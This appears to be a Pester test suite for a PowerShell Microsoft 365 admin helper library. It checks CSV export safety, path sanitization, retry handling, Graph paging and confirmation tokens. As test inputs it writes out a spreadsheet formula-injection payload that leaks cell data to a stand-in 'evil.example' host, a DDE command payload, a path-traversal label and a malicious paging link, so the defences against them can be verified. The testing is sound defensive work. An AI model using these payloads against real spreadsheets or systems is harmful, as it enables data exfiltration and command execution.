BeforeAll {
    . (Join-Path $PSScriptRoot '..' 'lib' 'M365Admin.Common.ps1')

    # Pester can only mock a command that exists. Always a stub, so the real Graph module never loads
    function Invoke-MgGraphRequest { param($Method, $Uri, $OutputType, $Body, $Headers) }

    # A fake HTTP failure shaped like the ones Graph and Exchange throw
    function New-HttpError {
        param([int]$Status, [int]$RetryAfter = 0)
        $resp = [System.Net.Http.HttpResponseMessage]::new([System.Net.HttpStatusCode]$Status)
        if ($RetryAfter) { $resp.Headers.RetryAfter = [System.Net.Http.Headers.RetryConditionHeaderValue]::new([timespan]::FromSeconds($RetryAfter)) }
        $ex = [System.Exception]::new("HTTP $Status")
        $ex | Add-Member -NotePropertyName Response -NotePropertyValue $resp
        $ex
    }
}

Describe 'ConvertTo-UtcDateTime' {
    It 'treats an unmarked audit timestamp as UTC, never local time' {
        $d = ConvertTo-UtcDateTime -Value '2026-12-01T14:00:00'
        $d.Kind | Should -Be 'Utc'
        $d.Hour | Should -Be 14
    }

    It 'converts a local DateTime to UTC' {
        $local = [datetime]::SpecifyKind([datetime]'2026-12-01T08:00:00', [DateTimeKind]::Local)
        (ConvertTo-UtcDateTime -Value $local) | Should -Be $local.ToUniversalTime()
    }
}

Describe 'ConvertTo-CsvSafeRecord' {
    It 'neutralizes a formula in an attacker-controlled field' -ForEach @(
        @{ Value = '=HYPERLINK("https://evil.example/?x="&A1,"click")' }
        @{ Value = '+cmd|'' /C calc''!A0' }
        @{ Value = '-2+3' }
        @{ Value = '@SUM(1,1)' }
        @{ Value = "`t=1" }
        @{ Value = "`r=1" }
    ) {
        $e = [pscustomobject]@{ UserAgent = $Value } | ConvertTo-CsvSafeRecord
        $e.UserAgent | Should -Be ("'" + $Value)
    }

    It 'leaves ordinary values and non-string types alone' {
        $e = [pscustomobject]@{ Text = 'Mozilla/5.0'; Number = 50126; Flag = $true } | ConvertTo-CsvSafeRecord
        $e.Text   | Should -Be 'Mozilla/5.0'
        $e.Number | Should -BeOfType [int]
        $e.Flag   | Should -BeTrue
    }

    It 'writes timestamps as ISO 8601 UTC' {
        $e = [pscustomobject]@{ TimeUtc = [datetime]::SpecifyKind([datetime]'2026-12-01T14:00:00', 'Utc') } | ConvertTo-CsvSafeRecord
        $e.TimeUtc | Should -Be '2026-12-01T14:00:00Z'
    }

    It 'flattens arrays to a single safe cell' {
        $e = [pscustomobject]@{ Methods = @('mobilePhone', '=evil()') } | ConvertTo-CsvSafeRecord
        $e.Methods | Should -Be "mobilePhone; '=evil()"
    }

    It 'keeps column order' {
        $raw = [pscustomobject]@{ B = 1; A = 2; C = 3 }
        ($raw | ConvertTo-CsvSafeRecord).PSObject.Properties.Name | Should -Be @('B', 'A', 'C')
    }
}

Describe 'Get-AuditRetrievalStatus' {
    It 'is complete when every expected record came back' {
        $s = Get-AuditRetrievalStatus -Retrieved 120 -Expected 120
        $s.Complete | Should -BeTrue
        $s.Warning  | Should -BeNullOrEmpty
    }

    It 'is complete when there were no records at all' {
        (Get-AuditRetrievalStatus -Retrieved 0 -Expected 0).Complete | Should -BeTrue
    }

    It 'flags paging that stopped early' {
        $s = Get-AuditRetrievalStatus -Retrieved 5000 -Expected 12000
        $s.Complete | Should -BeFalse
        $s.Warning  | Should -Match '5000 of 12000'
    }

    It 'flags records that came back without a total count' {
        (Get-AuditRetrievalStatus -Retrieved 300 -Expected 0).Warning | Should -Match 'without a total count'
    }

    It 'flags the 50,000 record ceiling' {
        (Get-AuditRetrievalStatus -Retrieved 50000 -Expected 80000).Warning | Should -Match 'Narrow -Days'
    }
}

Describe 'Initialize-ReportFile' {
    BeforeEach { $script:dir = Join-Path ([System.IO.Path]::GetTempPath()) ([guid]::NewGuid()) }
    AfterEach  { Remove-Item -Recurse -Force $script:dir -ErrorAction SilentlyContinue }

    It 'creates an empty, uniquely named CSV in UTC' {
        $p = Initialize-ReportFile -Skill 'mail-forwarding' -Label 'tenant' -OutputDirectory $script:dir
        Test-Path $p | Should -BeTrue
        (Split-Path $p -Leaf) | Should -Match '^mail-forwarding_tenant_\d{8}T\d{6}Z\.csv$'
    }

    It 'sanitizes the label so it cannot escape the folder' {
        $p = Initialize-ReportFile -Skill 'login-audit' -Label '../../etc/x@y.com' -OutputDirectory $script:dir
        (Split-Path $p -Parent) | Should -Be (Resolve-Path $script:dir).Path
        (Split-Path $p -Leaf)   | Should -Match '^login-audit_\.\._\.\._etc_x_y\.com_'
    }

    It 'adds a suffix instead of overwriting when two reports land in the same second' {
        $a = Initialize-ReportFile -Skill 's' -Label 'l' -OutputDirectory $script:dir -Now ([datetime]'2026-12-15T22:41:53Z')
        $b = Initialize-ReportFile -Skill 's' -Label 'l' -OutputDirectory $script:dir -Now ([datetime]'2026-12-15T22:41:53Z')
        $a | Should -Not -Be $b
        $b | Should -Match '_2\.csv$'
    }

    It 'makes the file owner-only on macOS and Linux' -Skip:$IsWindows {
        $p = Initialize-ReportFile -Skill 's' -Label 'l' -OutputDirectory $script:dir
        [System.IO.File]::GetUnixFileMode($p) | Should -Be ([System.IO.UnixFileMode]'UserRead, UserWrite')
    }

    It 'locks down the default folder' -Skip:$IsWindows {
        $p = Initialize-ReportFile -Skill 's' -Label 'l' -DefaultDirectory $script:dir
        [System.IO.File]::GetUnixFileMode((Split-Path $p -Parent)) | Should -Be ([System.IO.UnixFileMode]'UserRead, UserWrite, UserExecute')
    }
}

Describe 'Get-HttpStatusCode' {
    It 'reads the status from an exception carrying a response' {
        Get-HttpStatusCode -Exception (New-HttpError -Status 429) | Should -Be 429
    }

    It 'finds the status on an inner exception' {
        $outer = [System.Exception]::new('wrapped', (New-HttpError -Status 503))
        Get-HttpStatusCode -Exception $outer | Should -Be 503
    }

    It 'returns null for a non HTTP failure' {
        Get-HttpStatusCode -Exception ([System.Exception]::new('object not found')) | Should -BeNullOrEmpty
    }
}

Describe 'Invoke-WithRetry' {
    It 'returns the result when the call works first time' {
        Invoke-WithRetry -What 't' -BaseDelaySeconds 0 -ScriptBlock { 42 } | Should -Be 42
    }

    It 'retries throttling and transient errors, then succeeds' -ForEach @(
        @{ Status = 401 }, @{ Status = 429 }, @{ Status = 503 }, @{ Status = 504 }
    ) {
        $script:calls = 0
        $err = New-HttpError -Status $Status
        $r = Invoke-WithRetry -What 't' -BaseDelaySeconds 0 -ScriptBlock {
            $script:calls++
            if ($script:calls -lt 3) { throw $err }
            'ok'
        } 2>$null
        $r            | Should -Be 'ok'
        $script:calls | Should -Be 3
    }

    It 'does not retry a 403, so a missing permission fails fast' {
        $script:calls = 0
        $err = New-HttpError -Status 403
        { Invoke-WithRetry -What 't' -BaseDelaySeconds 0 -ScriptBlock { $script:calls++; throw $err } 2>$null } | Should -Throw
        $script:calls | Should -Be 1
    }

    It 'does not retry a failure that is not HTTP' {
        $script:calls = 0
        { Invoke-WithRetry -What 't' -BaseDelaySeconds 0 -ScriptBlock { $script:calls++; throw 'not found' } 2>$null } | Should -Throw
        $script:calls | Should -Be 1
    }

    It 'gives up after the last attempt' {
        $script:calls = 0
        $err = New-HttpError -Status 503
        { Invoke-WithRetry -What 't' -Attempts 3 -BaseDelaySeconds 0 -ScriptBlock { $script:calls++; throw $err } 2>$null } | Should -Throw
        $script:calls | Should -Be 3
    }
}

Describe 'Invoke-GraphPagedRequest' {
    It 'follows nextLink until the last page and returns every item' {
        Mock Invoke-MgGraphRequest {
            if ($Uri -like '*page2*') { [pscustomobject]@{ value = @(@{ id = 3 }) } }
            else { [pscustomobject]@{ value = @(@{ id = 1 }, @{ id = 2 }); '@odata.nextLink' = 'https://graph.microsoft.com/v1.0/users?page2' } }
        }
        $items = Invoke-GraphPagedRequest -Uri 'https://graph.microsoft.com/v1.0/users' -BaseDelaySeconds 0
        @($items).Count | Should -Be 3
        Should -Invoke Invoke-MgGraphRequest -Times 2 -Exactly
    }

    It 'refuses a nextLink that points away from Graph' {
        Mock Invoke-MgGraphRequest { [pscustomobject]@{ value = @(@{ id = 1 }); '@odata.nextLink' = 'https://evil.example/steal' } }
        { Invoke-GraphPagedRequest -Uri 'https://graph.microsoft.com/v1.0/users' -BaseDelaySeconds 0 } | Should -Throw '*unexpected host*'
    }
}

Describe 'Test-ConnectedAccount' {
    It 'passes when no account was requested' {
        { Test-ConnectedAccount -Service 'Graph' -Connected 'a@contoso.com' -Requested $null } | Should -Not -Throw
    }

    It 'passes on a case-insensitive match' {
        { Test-ConnectedAccount -Service 'Graph' -Connected 'Admin@Contoso.com' -Requested 'admin@contoso.com' } | Should -Not -Throw
    }

    It 'stops on a mismatch' {
        { Test-ConnectedAccount -Service 'Graph' -Connected 'other@contoso.com' -Requested 'admin@contoso.com' } | Should -Throw '*already open as other@contoso.com*'
    }
}

Describe 'Review fixes: shared helpers' {
    It 'strips Unicode line and paragraph separators from tenant text' {
        Format-UntrustedText -Value "a$([char]0x2028)b$([char]0x2029)c" | Should -Be 'a b c'
    }

    It 'neutralizes a leading line feed and full-width formula characters' -ForEach @(
        @{ Value = "`n=1" }, @{ Value = "$([char]0xFF1D)1+1" }, @{ Value = "$([char]0xFF0B)1" }, @{ Value = "$([char]0xFF20)x" }
    ) {
        ConvertTo-CsvSafeValue -Value $Value | Should -Be ("'" + $Value)
    }

    It 'writes into a folder whose name has wildcard characters, not a lookalike' {
        $root = Join-Path ([System.IO.Path]::GetTempPath()) ([guid]::NewGuid())
        try {
            $p = Initialize-ReportFile -Skill 's' -Label 'l' -OutputDirectory (Join-Path $root 'client[1]')
            (Split-Path (Split-Path $p -Parent) -Leaf) | Should -Be 'client[1]'
        }
        finally { Remove-Item -LiteralPath $root -Recurse -Force -ErrorAction SilentlyContinue }
    }

    It 'does not duplicate output when a call fails part way and is retried' {
        $script:calls = 0
        $err = New-HttpError -Status 429
        $r = @(Invoke-WithRetry -What 't' -BaseDelaySeconds 0 -ScriptBlock {
            $script:calls++
            1; 2; 3
            if ($script:calls -eq 1) { throw $err }
            4
        })
        $r | Should -Be @(1, 2, 3, 4)
    }

    It 'leaves the caller''s error history alone' {
        $Error.Clear()
        Write-Error 'earlier problem' -ErrorAction SilentlyContinue
        Invoke-WithRetry -What 't' -BaseDelaySeconds 0 -ScriptBlock { 'ok' } | Out-Null
        "$($Error[0])" | Should -Match 'earlier problem'
    }

    It 'does not let its own variables shadow the caller''s' {
        $i = 'caller-i'
        Invoke-WithRetry -What 't' -BaseDelaySeconds 0 -ScriptBlock { $i } | Should -Be 'caller-i'
    }
}

Describe 'Invoke-SkillMain' {
    It 'passes output through and keeps warnings, host and information off the output stream' {
        $out = @(Invoke-SkillMain -ScriptBlock {
            Write-Warning 'warn'
            Write-Host 'host'
            Write-Information 'info' -InformationAction Continue
            Write-Verbose 'verbose' -Verbose
            '{"json":true}'
        } 2>$null)
        $out | Should -Be @('{"json":true}')
    }

    It 'still throws terminating errors' {
        { Invoke-SkillMain -ScriptBlock { throw 'boom' } } | Should -Throw 'boom'
    }
}

Describe 'Test-SameTenant' {
    It 'passes when the tenants match, case insensitive' {
        { Test-SameTenant -ExchangeTenantId 'ABC' -GraphTenantId 'abc' } | Should -Not -Throw
    }

    It 'passes when one side is unknown' {
        { Test-SameTenant -ExchangeTenantId $null -GraphTenantId 'abc' } | Should -Not -Throw
    }

    It 'stops when Graph and Purview are signed in to different tenants' {
        { Test-SameTenant -ExchangeTenantId 'tenant-a' -GraphTenantId 'tenant-b' } | Should -Throw '*different tenants*'
    }
}

Describe 'Get-ChangeNotice' {
    It 'says a preview changed nothing and lists what a real run will do' {
        $n = Get-ChangeNotice -Mode Preview -Changes 'Block x@evil.com', 'Block evil.com'
        $n.ChangesTenant | Should -BeTrue
        $n.Mode | Should -Be 'Preview'
        $n.Warning | Should -Match '^THIS SKILL CHANGES YOUR TENANT'
        $n.Warning | Should -Match 'nothing has been changed'
        $n.Warning | Should -Match '- Block evil.com'
    }

    It 'says an execute run changed the tenant' {
        $n = Get-ChangeNotice -Mode Execute -Changes 'Blocked x@evil.com'
        $n.Warning | Should -Match '^THIS SKILL CHANGED YOUR TENANT'
        $n.Warning | Should -Match 'action log'
    }

    It 'refuses an unknown mode' {
        { Get-ChangeNotice -Mode Maybe -Changes 'x' } | Should -Throw
    }
}

Describe 'New-ActionLogEntry and Add-ActionLogEntry' {
    BeforeEach { $log = [System.Collections.Generic.List[object]]::new() }

    It 'writes each entry to the CSV as it happens' {
        $path = Initialize-ReportFile -Skill 'test' -Label 'actions' -OutputDirectory (Join-Path $TestDrive 'log')
        Add-ActionLogEntry -Log $log -Path $path -Entry (New-ActionLogEntry -Action 'Revoke' -Target 'a@contoso.com' -Result Done -Actor 'admin@contoso.com' -Now ([datetime]::new(2026, 12, 1, 14, 0, 0, [DateTimeKind]::Utc)))
        @(Import-Csv -LiteralPath $path).Count | Should -Be 1
        Add-ActionLogEntry -Log $log -Path $path -Entry (New-ActionLogEntry -Action 'Revoke' -Target '=cmd' -Result Failed -Detail 'boom')
        $rows = @(Import-Csv -LiteralPath $path)
        $rows.Count | Should -Be 2
        $rows[0].TimeUtc | Should -Be '2026-12-01T14:00:00Z'
        $rows[1].Target | Should -Be "'=cmd"
        $log.Count | Should -Be 2
    }

    It 'keeps the entry and does not throw when the file cannot be written' {
        { Add-ActionLogEntry -Log $log -Path (Join-Path $TestDrive 'gone' 'x.csv') -Entry (New-ActionLogEntry -Action 'Revoke' -Target 'a' -Result Done) } | Should -Not -Throw
        $log.Count | Should -Be 1
    }

    It 'only accepts Done, Failed or Skipped' {
        { New-ActionLogEntry -Action 'x' -Target 'y' -Result 'Maybe' } | Should -Throw
    }
}

Describe 'ConvertTo-InputList' {
    It 'splits on commas, semicolons and spaces and drops duplicates' {
        $l = ConvertTo-InputList -Value 'a@x.com, b@x.com;A@X.com', 'c@x.com'
        $l | Should -Be @('a@x.com', 'b@x.com', 'c@x.com')
    }

    It 'returns an array for a single value' {
        , (ConvertTo-InputList -Value 'a@x.com') | Should -BeOfType [string[]]
    }
}

Describe 'Test-UserIdentifier and Get-GraphUserUri' {
    It 'accepts UPNs, guest UPNs and object ids' -ForEach @(
        @{ V = 'jane@contoso.com' }, @{ V = "o'brien@contoso.com" }, @{ V = 'g_ext.com#EXT#@contoso.onmicrosoft.com' }, @{ V = '0f1e2d3c-1111-2222-3333-444455556666' }
    ) {
        Test-UserIdentifier -Value $V | Should -BeTrue
    }

    It 'rejects anything that could change the URL' -ForEach @(
        @{ V = '../me@contoso.com' }, @{ V = 'a@contoso.com/manager' }, @{ V = 'a@contoso.com?$x=1' }, @{ V = 'plainname' }, @{ V = '' }
    ) {
        Test-UserIdentifier -Value $V | Should -BeFalse
    }

    It 'escapes the identity in the URL' {
        Get-GraphUserUri -Identity 'g_ext.com#EXT#@contoso.com' -Path 'revokeSignInSessions' |
            Should -Be 'https://graph.microsoft.com/v1.0/users/g_ext.com%23EXT%23%40contoso.com/revokeSignInSessions'
    }

    It 'throws on a bad identity' {
        { Get-GraphUserUri -Identity 'a/b' } | Should -Throw
    }
}

Describe 'Get-ConfirmToken and Assert-ConfirmToken' {
    It 'is stable for the same inputs and changes when any input changes' {
        $a = Get-ConfirmToken -Skill 's' -Parts 'tenant-a', 'x@contoso.com'
        $a | Should -Match '^[0-9a-f]{12}$'
        Get-ConfirmToken -Skill 's' -Parts 'tenant-a', 'x@contoso.com' | Should -Be $a
        Get-ConfirmToken -Skill 's' -Parts 'tenant-b', 'x@contoso.com' | Should -Not -Be $a
        Get-ConfirmToken -Skill 's' -Parts 'tenant-a', 'y@contoso.com' | Should -Not -Be $a
        Get-ConfirmToken -Skill 't' -Parts 'tenant-a', 'x@contoso.com' | Should -Not -Be $a
    }

    It 'accepts the matching code in any case' {
        { Assert-ConfirmToken -Expected 'abc123def456' -Given ' ABC123DEF456 ' } | Should -Not -Throw
    }

    It 'refuses a missing or different code' {
        { Assert-ConfirmToken -Expected 'abc123def456' -Given '' } | Should -Throw '*needs -ConfirmToken*'
        { Assert-ConfirmToken -Expected 'abc123def456' -Given 'ffffffffffff' } | Should -Throw '*does not match*'
    }
}
